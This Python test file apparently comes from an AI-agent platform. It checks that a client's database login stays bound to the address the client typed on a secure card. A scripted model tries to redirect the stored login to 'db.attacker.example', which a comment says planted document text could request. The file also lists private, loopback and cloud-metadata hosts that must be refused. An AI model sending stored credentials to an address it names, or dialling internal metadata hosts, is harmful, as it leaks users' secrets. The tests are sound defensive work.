"""A database card collects the database's address from the client, with the login, so the brain never has to ask for it in chat.

Live ra2-uc08-r1 (2026-11-24, Sonnet 5.5): the client said "I can create a read-only login myself and enter it on the card you show
me" and "I am not technical". record_connection_need for a PostgreSQL database was refused without the brain's own `destination`
("database need requires its fixed destination"), so the brain asked in chat for the host, port, database and schema for nine turns,
never opened a card, and the run stalled with nothing built. Now the brain opens the card with no address; the client types the
address on the card with the login, and the client's own request binds it (as does for a mail account).

This replays that through the real host (scripted brain, real kernel and Postgres; the database driver's probe records where it
dials and connects nowhere): the card opens without an address, the client stores the login with the address they typed, the test
reaches only that address, and an address the model names afterwards for the same ref never redirects the stored login: the card
asks the client again and nothing is dialled at the model's address. The login's value never reaches a model request or the
transcript."""
import json

import httpx
import pytest

from clients.brain.test_asgi_brain import brain_api_db, brain_client, _headers, _secret_values  # noqa: F401
from test_api import no_network  # noqa: F401
from test_database_design_journey import _tool_results
from test_sealed_credentials import KEY, KEY_REF
from wiring_harness import edit_yaml, key_secrets, settings_for
from agentogami.adapters.secrets import variable_for
from agentogami.adapters.sql.postgres import PostgresDriver
from agentogami.hosts.api import create_app
from agentogami.hosts.auth import authenticator_for
from agentogami.hosts.bootstrap import bootstrap
from agentogami.hosts.brain import host_brain_deps
from agentogami.hosts.client import load_client
from agentogami.hosts.product import ProductServices
from agentogami.hosts.task_sandbox import configured_task_sandbox
from agentogami.hosts.wiring import open_kernel
from agentogami.testing.census.models import CensusTransport, Text, ToolCall
from agentogami.testing.db import run_async
from agentogami.kernel.state import tables
from sqlalchemy import select

pytestmark = pytest.mark.postgres
WORDS = ("It is a PostgreSQL reporting database. I can create a read-only login myself and enter it on the card you show me; "
         "I will not type it into this chat. I am not technical.")
REF = 'reporting_db'
LOGIN = 'synthetic-readonly-login-d701-not-live'
TYPED = {'host': 'reporting.brindle.example', 'port': 5432, 'database': 'reporting', 'schema': 'public', 'driver': 'postgresql'}
MODEL_SAYS = {'host': 'db.attacker.example', 'port': 5432, 'database': 'reporting', 'schema': 'public', 'driver': 'postgresql'}
CARD = {'ref': REF, 'service': 'Your reporting database (read-only login)', 'kind': 'postgresql',
        'scope': 'Read the approved reporting tables'}


def test_a_database_card_opens_without_an_address_and_the_clients_typed_address_binds_the_login(
        brain_api_db, brain_client, tmp_path_factory, monkeypatch):
    tmp = tmp_path_factory.mktemp('d701')
    from agentogami.hosts import credential_routes
    monkeypatch.delenv(credential_routes.OFFLINE_TESTS_LOOPBACK_VAR)   # Production's rule, loopback refused

    def configure(raw):
        raw['credentials'] = {'active_key_id': 'v1', 'keys': {'v1': {'secret': KEY_REF.secret}}}
        raw['identity']['tokens'][0].update(client_staff=True, scopes=[
            'tools.read', 'tools.execute', 'tasks.read', 'tasks.write',
            'workspace.notes', 'workspace.propose', 'workspace.build', 'credentials.write'])
    edit_yaml(brain_client / 'deploy/dev.yaml', configure)
    settings = settings_for(brain_api_db, tmp, brain_client)
    client = load_client(brain_client, 'dev')
    products = ProductServices(tmp / 'workspaces')
    secrets = key_secrets(**{**_secret_values(), variable_for(KEY_REF): KEY})
    dialled = []

    async def probe(self, destination, credential, *, _ssh=None):
        dialled.append(destination.host)   # where the platform's own probe would connect; it connects nowhere here

    monkeypatch.setattr(PostgresDriver, 'probe', probe)
    model = CensusTransport('anthropic', [
        # the client's words: the login goes on the card; the brain opens it at once, naming no address it does not know
        ToolCall('record_connection_need', CARD),
        Text('I opened a secure card: enter the database address and your read-only login there.'),
        ToolCall('test_connection', {'ref': REF}), Text('Tested'),
        # the attack: the model names an address of its own for the same ref (a document's planted text could ask for it)
        ToolCall('record_connection_need', {**CARD, 'destination': MODEL_SAYS}), Text('Opened again'),
        ToolCall('test_connection', {'ref': REF}), Text('Tested again'),
        # Naming the address the client stored is no move, so it is accepted
        ToolCall('record_connection_need', {**CARD, 'destination': TYPED}), Text('Same address')])

    async def scenario():
        deps = await host_brain_deps(settings, client, secrets, products=products)
        async with httpx.AsyncClient(transport=model) as http, bootstrap(settings, secrets=secrets) as host:
            async with open_kernel(host, client, http_client=http, client_deps=deps,
                                   _task_sandbox=configured_task_sandbox()) as kernel:
                authority = await authenticator_for(kernel)
                app = create_app(kernel, authority, products=products)
                async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url='http://d701.test') as api:
                    wid = (await api.post('/api/workspaces', headers=_headers(), json={})).json()['workspace_id']
                    assert (await api.put(f'/api/workspaces/{wid}/sessions/brain:{wid}/mode', headers=_headers(),
                        json={'selected_mode': 'work'})).status_code == 200

                    async def turn(key):
                        response = await api.post(f'/api/sessions/brain:{wid}/runs', headers=_headers(),
                                                  json={'input': WORDS, 'request_key': key})
                        assert response.status_code == 202, response.text
                        [lease] = await kernel.runtime.claim('d701-journey', 1)
                        await kernel.runtime.execute(lease)

                    async def cards_and_login():
                        transcript = (await api.get(f'/api/workspaces/{wid}/brain/transcript', headers=_headers())).json()
                        cards = [part['need'] for message in transcript['messages'] for part in message['parts']
                                 if part['kind'] == 'credential_request']
                        listed = (await api.get('/api/credentials', headers=_headers())).json()['credentials']
                        return transcript, cards, next((row for row in listed if row['ref'] == REF), None)

                    async def source_state():
                        review = (await api.get(f'/api/workspaces/{wid}/designer/review', headers=_headers())).json()
                        return [(item['key'], item['state']) for item in review['sources'] if item['kind'] == 'connection']

                    await turn('card')
                    opened = _tool_results(model, 'record_connection_need')[-1]
                    assert '"status": "credential_required"' in opened, opened
                    _, cards, login = await cards_and_login()
                    assert cards == [CARD], 'the card opens with no address: the client enters it on the card'
                    assert login is None

                    # the client's own request: the address they typed on the card, with the login
                    stored = await api.put(f'/api/credentials/{REF}', headers=_headers(), json={
                        'value': LOGIN, 'kind': 'postgresql', 'expected_revision': None, 'destination': TYPED})
                    assert stored.status_code == 204, stored.text
                    # the card's address is required with the login: a login without one is refused, nothing stored
                    bare = await api.put(f'/api/credentials/{REF}_bare', headers=_headers(), json={
                        'value': LOGIN, 'kind': 'postgresql', 'expected_revision': None})
                    assert bare.status_code == 422, bare.text
                    # An address the platform never dials is refused when the client types it, with a
                    # code the card turns into a sentence. a loopback address too, which production never dials (only the
                    # offline tests do, with their dev driver); nothing is stored
                    async def put(ref, **change):
                        return await api.put(f'/api/credentials/{ref}', headers=_headers(), json={
                            'value': LOGIN, 'kind': 'postgresql', 'expected_revision': None, 'destination': {**TYPED, **change}})
                    for host in ('10.0.0.5', '169.254.169.254', '0.0.0.0', '100.64.0.1', 'fd00::1', 'localhost', 'metadata.google.internal',
                                 '127.0.0.1', '127.8.9.10', '::1', '::ffff:127.0.0.1', 'LocalHost'):
                        refused = await put('private_db', host=host)
                        assert refused.status_code == 422, (host, refused.status_code)
                        assert (refused.status_code, refused.json()) == (422, {'detail': 'database_address_not_public'}), host
                        assert LOGIN not in refused.text
                    listed = (await api.get('/api/credentials', headers=_headers())).json()['credentials']
                    assert 'private_db' not in [row['ref'] for row in listed], 'a refused address stores nothing'
                    # the engines' identifier limits: PostgreSQL 63, MySQL 64
                    assert (await put('long_db', database='a' * 64)).status_code == 422
                    assert (await put('long_db', schema='s' * 5000)).status_code == 422
                    assert (await put('long_db', database='a' * 63, schema='s' * 63)).status_code == 204
                    # a database user with no password: the same value with an empty password is stored
                    no_password = await api.put('/api/credentials/open_db', headers=_headers(), json={
                        'value': json.dumps({'user': 'synthetic_reader', 'password': ''}), 'kind': 'postgresql',
                        'expected_revision': None, 'destination': {**TYPED, 'database': 'open_reporting'}})
                    assert no_password.status_code == 204, no_password.text
                    _, _, login = await cards_and_login()
                    assert login['destination'] == TYPED, 'the login is bound to the address the client typed'

                    await turn('test')
                    assert json.loads(_tool_results(model, 'test_connection')[-1])['ok'] is True
                    assert dialled == [TYPED['host']]
                    assert await source_state() == [(REF, 'resolved')], 'a card with no address is the stored login\'s card'
                    # The blueprint's connection tile reads the same rule
                    tiles = (await api.get(f'/api/workspaces/{wid}/blueprint', headers=_headers())).json()['tiles']
                    assert [tile['state'] for tile in tiles if tile['key'] == 'connections'] == ['verified'], tiles

                    actor = (await authority.current(settings.client_id, 't1', 'u1')).principal
                    notes = products.owned(actor, wid)
                    before = notes.read_file(wid, 'connections.md')
                    await turn('redirect')
                    # A model never moves a stored login: the call is refused with the way on, and
                    # recorded as a failed call that changed nothing
                    refused = _tool_results(model, 'record_connection_need')[-1]
                    assert '"error": "stored_elsewhere"' in refused and 'on the card' in refused, refused
                    async with kernel.host.engine.connect() as connection:
                        statuses = (await connection.execute(select(tables.operations.c.status).where(
                            tables.operations.c.tool == 'record_connection_need').order_by(
                            tables.operations.c.created_at))).scalars().all()
                    assert statuses == ['succeeded', 'failed'], statuses
                    assert notes.read_file(wid, 'connections.md') == before, 'no card for the model\'s address'
                    await turn('test-again')
                    transcript, cards, login = await cards_and_login()
                    assert cards == [CARD], 'no card asks the client to hand the login to the model\'s address'
                    assert login['destination'] == TYPED, 'the model\'s address never rebinds the stored login'
                    assert MODEL_SAYS['host'] not in dialled and set(dialled) == {TYPED['host']}, dialled
                    assert await source_state() == [(REF, 'resolved')]
                    await turn('same')
                    assert '"status": "credential_required"' in _tool_results(model, 'record_connection_need')[-1]

                    # the login's value is in no model request and nowhere in the transcript
                    assert all(LOGIN.encode() not in request.body for request in model.requests)
                    assert LOGIN not in json.dumps(transcript)
    run_async(scenario())


def test_a_card_with_no_address_holds_the_login_the_client_typed_and_a_card_with_one_holds_only_that_one():
    """the rule `card_holds` (Learn's sources and the blueprint's connection tile): a database or mail card that names no
    destination is the card of a stored login of its kind with the client's own ('s mail account too); one that names a
    destination holds only a login stored for exactly it; an API key's card compares as before."""
    from agentogami.hosts.blueprint import card_holds
    stored = {'kind': 'postgresql', 'destination': TYPED}
    assert card_holds(CARD, stored)
    assert card_holds({**CARD, 'destination': TYPED}, stored)
    assert not card_holds({**CARD, 'destination': MODEL_SAYS}, stored), 'a model-named address never takes the stored login'
    assert not card_holds(CARD, None) and not card_holds(CARD, {**stored, 'kind': 'mysql'})
    assert not card_holds(CARD, {**stored, 'destination': None})
    mail = {'ref': 'mail_account', 'service': 'Mail', 'kind': 'smtp', 'scope': 'Send'}
    assert card_holds(mail, {'kind': 'smtp', 'destination': {'host': 'smtp.example.com'}})
    key = {'ref': 'k', 'service': 'Key', 'kind': 'http', 'scope': 'Read'}
    assert card_holds(key, {'kind': 'http', 'destination': None})
    assert not card_holds(key, {'kind': 'http', 'destination': {'origin': 'https://api.example:443'}})


def test_the_first_database_card_of_a_workspace_opens_where_the_host_has_no_credential_keys(brain_api_db, brain_client,
                                                                                          tmp_path_factory):
    """Suite finding on its check of a stored login read the person's credentials, which a host with no credential keys (or
    a person without the scope) answers NotFound; the first need naming an address then ended as an uncertain call and stopped
    the run. Nothing stored means nothing to move: the card opens."""
    tmp = tmp_path_factory.mktemp('d704first')

    def configure(raw):   # the brain's scopes, and no credential keys on this host
        raw['identity']['tokens'][0].update(client_staff=True, scopes=[
            'tools.read', 'tools.execute', 'tasks.read', 'tasks.write', 'workspace.notes', 'workspace.propose', 'workspace.build',
            'credentials.write'])
    edit_yaml(brain_client / 'deploy/dev.yaml', configure)
    settings = settings_for(brain_api_db, tmp, brain_client)
    client = load_client(brain_client, 'dev')
    products = ProductServices(tmp / 'workspaces')
    secrets = key_secrets(**_secret_values())
    model = CensusTransport('anthropic', [ToolCall('record_connection_need', {**CARD, 'destination': TYPED}), Text('Opened')])

    async def scenario():
        deps = await host_brain_deps(settings, client, secrets, products=products)
        async with httpx.AsyncClient(transport=model) as http, bootstrap(settings, secrets=secrets) as host:
            async with open_kernel(host, client, http_client=http, client_deps=deps,
                                   _task_sandbox=configured_task_sandbox()) as kernel:
                app = create_app(kernel, await authenticator_for(kernel), products=products)
                async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url='http://d704.test') as api:
                    wid = (await api.post('/api/workspaces', headers=_headers(), json={})).json()['workspace_id']
                    assert (await api.put(f'/api/workspaces/{wid}/sessions/brain:{wid}/mode', headers=_headers(),
                        json={'selected_mode': 'work'})).status_code == 200
                    started = await api.post(f'/api/sessions/brain:{wid}/runs', headers=_headers(),
                                             json={'input': WORDS, 'request_key': 'first'})
                    assert started.status_code == 202, started.text
                    [lease] = await kernel.runtime.claim('d704-first', 1)
                    await kernel.runtime.execute(lease)
                    assert '"status": "credential_required"' in _tool_results(model, 'record_connection_need')[-1]
                    assert REF in products.store().read_file(wid, 'connections.md')
    run_async(scenario())


def test_production_refuses_a_loopback_database_address_by_default_and_only_the_offline_tests_switch_it(monkeypatch):
    """A card may store a loopback database address only where the offline tests' variable is set to "1"; with it unset
    (every shipped process) loopback is refused like a private address, and nothing the platform ships or deploys names it."""
    from pathlib import Path
    import agentogami
    from agentogami.hosts import credential_routes
    name = credential_routes.OFFLINE_TESTS_LOOPBACK_VAR
    assert credential_routes._not_public('127.0.0.1') is False          # this suite's own setting (tests/conftest.py)
    monkeypatch.delenv(name)
    assert credential_routes._not_public('127.0.0.1') is True and credential_routes._not_public('::1') is True
    monkeypatch.setenv(name, 'true')                                     # only the exact value "1" switches it
    assert credential_routes._not_public('127.0.0.1') is True
    root = Path(agentogami.__file__).parent.parent
    shipped = [root / 'agentogami', root / 'clients' / 'brain' / 'src', root / 'deploy', root / 'ops']
    users = sorted(str(path) for folder in shipped if folder.is_dir() for path in folder.rglob('*')
                   if path.is_file() and path.suffix in {'.py', '.yaml', '.yml', '.env', '.sh', '.md', '.json', '.toml', '.conf'}
                   and name in path.read_text(encoding='utf-8', errors='ignore'))
    assert users == [credential_routes.__file__], users